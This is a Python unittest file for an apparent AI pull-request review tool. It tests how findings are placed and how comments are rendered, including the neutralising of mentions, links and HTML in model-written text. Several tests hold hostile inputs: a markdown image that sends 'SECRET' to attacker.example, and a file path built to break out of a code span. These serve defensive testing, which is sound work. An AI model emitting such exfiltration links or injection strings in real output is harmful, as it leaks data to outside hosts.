from __future__ import annotations

import unittest

from dsr.diff import FileDiff
from dsr.findings import (
    Placed,
    check_summary,
    inline_comment,
    place,
    review_body,
)
from dsr.model import Finding


def fd(path, lines):
    return FileDiff(path=path, old_path=None, status="modified", binary=False,
                    text="", new_lines=set(lines))


def fnd(file="src/a.ts", line=3, sev="major", title="T", body="B"):
    return Finding(file=file, line=line, severity=sev, title=title, body=body)


OFF_INTRO = ("Not on a changed line, so these have no inline thread. "
             "For each, either fix it or say why not, in one PR comment:")

REVIEWABLE = {"src/a.ts": fd("src/a.ts", [1, 2, 3, 4])}


class PlaceTests(unittest.TestCase):
    def test_place_split(self):
        blocker = fnd(line=3, sev="blocker", title="inline")
        major_off = fnd(line=99, sev="major", title="off")
        minor = fnd(line=2, sev="minor", title="minor")
        gone = fnd(file="src/zzz.ts", sev="blocker", title="gone")
        p = place([blocker, major_off, minor, gone], REVIEWABLE, "major")
        self.assertEqual([f.title for f in p.inline], ["inline"])
        self.assertEqual([f.title for f in p.off_diff], ["off"])
        self.assertEqual([f.title for f in p.minor], ["minor"])
        self.assertEqual(p.must_fix_count, 2)

    def test_bar_blocker_makes_major_minor(self):
        p = place([fnd(sev="major")], REVIEWABLE, "blocker")
        self.assertEqual(len(p.minor), 1)
        self.assertEqual(p.must_fix_count, 0)

    def test_unknown_severity_is_minor_not_crash(self):
        p = place([fnd(sev="catastrophic")], REVIEWABLE, "major")
        self.assertEqual(len(p.minor), 1)

    def test_place_caps(self):
        f = fnd(title="t" * 500, body="b" * 5000)
        p = place([f], REVIEWABLE, "major")
        got = p.inline[0]
        self.assertLessEqual(len(got.title), 200)
        self.assertLessEqual(len(got.body), 1500)
        self.assertTrue(got.title.endswith("…"))
        self.assertTrue(got.body.endswith("…"))
        # the caller's finding is not mutated
        self.assertEqual(len(f.body), 5000)

    def test_short_text_untouched(self):
        p = place([fnd(title="short", body="short body")], REVIEWABLE, "major")
        self.assertEqual(p.inline[0].title, "short")
        self.assertEqual(p.inline[0].body, "short body")


class RenderTests(unittest.TestCase):
    def test_inline_comment_shape(self):
        c = inline_comment(fnd(file="src/a.ts", line=3, sev="major", title="Bad", body="why"))
        self.assertEqual(c, {"path": "src/a.ts", "line": 3, "side": "RIGHT",
                             "body": "**[major] Bad**\n\nwhy"})

    def test_title_newlines_collapsed(self):
        c = inline_comment(fnd(title="a\nb\r\nc"))
        self.assertTrue(c["body"].startswith("**[major] a b c**\n\n"))

    def test_mentions_neutralised_everywhere(self):
        f = fnd(title="ping @octocat", body="cc @octocat and @org/team")
        c = inline_comment(f)
        self.assertNotIn("@octocat", c["body"])
        self.assertNotIn("@org", c["body"])
        self.assertIn("@​octocat", c["body"])
        p = Placed(inline=[f], off_diff=[f], minor=[f])
        self.assertNotIn("@octocat", review_body(p, "abc1234def"))
        _, summary = check_summary("review", placed=p, model="m", cost=0.1)
        self.assertNotIn("@octocat", summary)
        self.assertNotIn("@org", summary)

    def test_review_body_copy(self):
        off = fnd(file="src/a.ts", line=9, sev="major", title="offt", body="offb")
        p = Placed(inline=[fnd()], off_diff=[off], minor=[])
        body = review_body(p, "abc1234def5678")
        self.assertIn("`abc1234`", body)
        self.assertNotIn("abc1234def", body)
        self.assertIn("2 must-fix findings", body)
        self.assertIn("Fixed in", body)
        self.assertIn("deepseek-review", body)
        self.assertIn("`src/a.ts:9` — [major] offt: offb", body)

    def test_review_body_inline_and_off_diff_split_the_count(self):
        off = fnd(file="src/a.ts", line=9, sev="major", title="offt", body="offb")
        body = review_body(Placed(inline=[fnd()], off_diff=[off], minor=[]), "abc1234")
        self.assertIn("2 must-fix findings: 1 inline below, 1 listed at the end of this review.", body)
        self.assertIn("For each inline one, either fix it and reply inline", body)
        self.assertNotIn("For each one,", body)
        self.assertIn("Minor notes are in the `deepseek-review` check; they need no action or reply.", body)
        self.assertEqual(body.count(OFF_INTRO), 1)
        self.assertNotIn("These could not be attached", body)
        self.assertNotIn("reply to the ones listed here", body)
        self.assertNotIn("must-fix findings, inline below", body)
        plain = review_body(Placed(inline=[fnd()], off_diff=[], minor=[]), "abc1234")
        self.assertIn('For each one, either fix it and reply inline "Fixed in `<sha>`", or reply inline '
                      "with one line on why not.", plain)  # spec §5 verbatim
        self.assertNotIn("PR comment", plain)
        self.assertNotIn("listed at the end", plain)

    def test_review_body_only_off_diff_has_no_inline_instruction(self):
        off = fnd(file="src/a.ts", line=9, sev="major", title="offt", body="offb")
        body = review_body(Placed(inline=[], off_diff=[off], minor=[]), "abc1234")
        self.assertIn("review of `abc1234`: 1 must-fix finding, listed at the end of this review.", body)
        self.assertNotIn("inline below", body)
        self.assertNotIn("reply inline", body)
        self.assertNotIn("either fix it and reply", body)
        self.assertIn("Minor notes are in the `deepseek-review` check; they need no action or reply.", body)
        self.assertEqual(body.count(OFF_INTRO), 1)
        self.assertIn("`src/a.ts:9` — [major] offt: offb", body)
        two = review_body(Placed(inline=[], off_diff=[off, off], minor=[]), "abc1234")
        self.assertIn("2 must-fix findings, listed at the end of this review.", two)

    def test_review_body_both_shapes_keep_singular_and_plural_right(self):
        off = fnd(line=9, title="offt")
        one_each = review_body(Placed(inline=[fnd()], off_diff=[off], minor=[]), "abc1234")
        self.assertIn("2 must-fix findings: 1 inline below, 1 listed at the end of this review.", one_each)
        many = review_body(Placed(inline=[fnd(), fnd()], off_diff=[off, off, off], minor=[]), "abc1234")
        self.assertIn("5 must-fix findings: 2 inline below, 3 listed at the end of this review.", many)

    def test_review_body_singular(self):
        body = review_body(Placed(inline=[fnd()], off_diff=[], minor=[]), "abc1234")
        self.assertIn("1 must-fix finding,", body)
        self.assertNotIn("1 must-fix findings", body)

    def test_review_body_without_off_diff_has_no_list(self):
        body = review_body(Placed(inline=[fnd()], off_diff=[], minor=[]), "abc1234")
        self.assertNotIn("—", body)

    def test_hostile_path_cannot_break_out(self):
        evil = "a`b\nc\x07d e.ts"
        off = fnd(file=evil, line=9, title="t", body="b")
        body = review_body(Placed(inline=[], off_diff=[off], minor=[]), "abc1234")
        line = [l for l in body.split("\n") if "— [major] t: b" in l]
        self.assertEqual(len(line), 1, body)
        # exactly one code span on that line: two backticks total
        self.assertEqual(line[0].count("`"), 2)
        self.assertNotIn("\x07", body)
        self.assertNotIn(" ", body)
        # the real path is untouched in the API payload
        self.assertEqual(inline_comment(off)["path"], evil)

    def assertDefanged(self, text, bad):
        """`bad` (live markdown/HTML/reference syntax) must not survive in `text`."""
        for b in bad:
            self.assertNotIn(b, text)
        self.assertIn("\u200b", text)

    def test_images_links_and_html_in_model_text_do_not_render(self):
        evil = ("![x](https://attacker.example/?d=SECRET) [a](https://x.example) "
                "![y][r] <img src=x> <!-- hidden --> </b> <https://x.example>\n\n"
                "[r]: https://attacker.example/p.png")
        c = inline_comment(fnd(title=evil, body=evil))
        self.assertDefanged(c["body"], ["](", "][", "]:", "<img", "<!--", "</b", "<https"])
        # the visible text is unchanged apart from invisible characters
        self.assertEqual(c["body"].replace("\u200b", ""),
                         "**[major] %s**\n\n%s" % (" ".join(evil.split()), evil))

    def test_cross_references_in_model_text_do_not_link(self):
        c = inline_comment(fnd(title="see owner/repo#12", body="and #5, shaiu/ausie#99 too"))
        self.assertDefanged(c["body"], ["repo#12", " #5", "ausie#99"])
        self.assertIn("#\u200b12", c["body"])

    def test_defang_reaches_review_body_and_check_summary(self):
        f = fnd(title="![x](https://a.example/i.png) owner/repo#12", body="<img src=x> [r]: u")
        _, summary = check_summary(
            "review", placed=Placed(inline=[f], off_diff=[f], minor=[f]), model="m", cost=0.1)
        body = review_body(Placed(inline=[], off_diff=[f], minor=[]), "abc1234")
        for text in (summary, body):
            self.assertDefanged(text, ["](", "<img", "repo#12", "]:"])
        # our own marker is left alone
        self.assertIn("<!-- deepseek-review:kind=review -->", summary)
        t, s = check_summary("failed", detail="![x](https://a.example/i.png)")
        self.assertNotIn("](", s)
        self.assertIn("<!-- deepseek-review:kind=failed -->", s)

    def test_defang_is_idempotent_and_leaves_plain_code_readable(self):
        c = inline_comment(fnd(body="call a[i](x) and @octocat and 1 < 2 and a<b"))
        again = inline_comment(fnd(body=c["body"].split("\n\n", 1)[1]))
        self.assertEqual(c["body"].split("\n\n", 1)[1], again["body"].split("\n\n", 1)[1])
        self.assertIn("1 < 2", c["body"])  # `<` followed by a space is not HTML
        self.assertEqual(c["body"].replace("\u200b", "").split("\n\n", 1)[1],
                         "call a[i](x) and @octocat and 1 < 2 and a<b")

    def test_check_summary_kinds(self):
        minor = [fnd(file="src/a.ts", line=2, sev="minor", title="nit one")]
        p = Placed(inline=[fnd()], off_diff=[], minor=minor)
        title, summary = check_summary(
            "review", placed=p, model="deepseek/x", cost=0.0123,
            withheld=["secrets/.env", "docs/readme.md"])
        self.assertEqual(title, "1 must-fix, 1 minor")
        self.assertIn("nit one", summary)
        self.assertIn("`src/a.ts:2` [minor] nit one", summary)
        self.assertIn("secrets/.env", summary)
        self.assertIn("docs/readme.md", summary)
        self.assertIn("deepseek/x", summary)
        self.assertIn("0.0123", summary)
        for kind in ("round_cap", "nothing_reviewable", "too_large", "failed"):
            t, s = check_summary(kind)
            self.assertTrue(t, kind)
            self.assertTrue(s, kind)

    def test_review_summary_unknown_cost_and_withheld_sanitised(self):
        p = Placed(inline=[], off_diff=[], minor=[])
        t, s = check_summary("review", placed=p, model="m", cost=None,
                             withheld=["a`b\nc.pem"])
        self.assertEqual(t, "0 must-fix, 0 minor")
        self.assertIn("unknown", s)
        self.assertNotIn("a`b", s)
        self.assertNotIn("c.pem\n`", s)
        self.assertNotIn("b\nc", s)

    def test_failed_detail_and_reason(self):
        t, s = check_summary("failed", detail="HTTP 500 from @someone")
        self.assertIn("HTTP 500", s)
        self.assertNotIn("@someone", s)
        t, s = check_summary("nothing_reviewable", reason="only docs changed")
        self.assertIn("only docs changed", s)

    def test_summary_carries_marker_for_round_count(self):
        _, s = check_summary("review", placed=Placed([], [], []), model="m")
        self.assertIn("<!-- deepseek-review:kind=review -->", s)
        _, s = check_summary("round_cap")
        self.assertIn("<!-- deepseek-review:kind=round_cap -->", s)

    def test_unknown_kind_raises(self):
        with self.assertRaises(ValueError):
            check_summary("bogus")


if __name__ == "__main__":
    unittest.main()
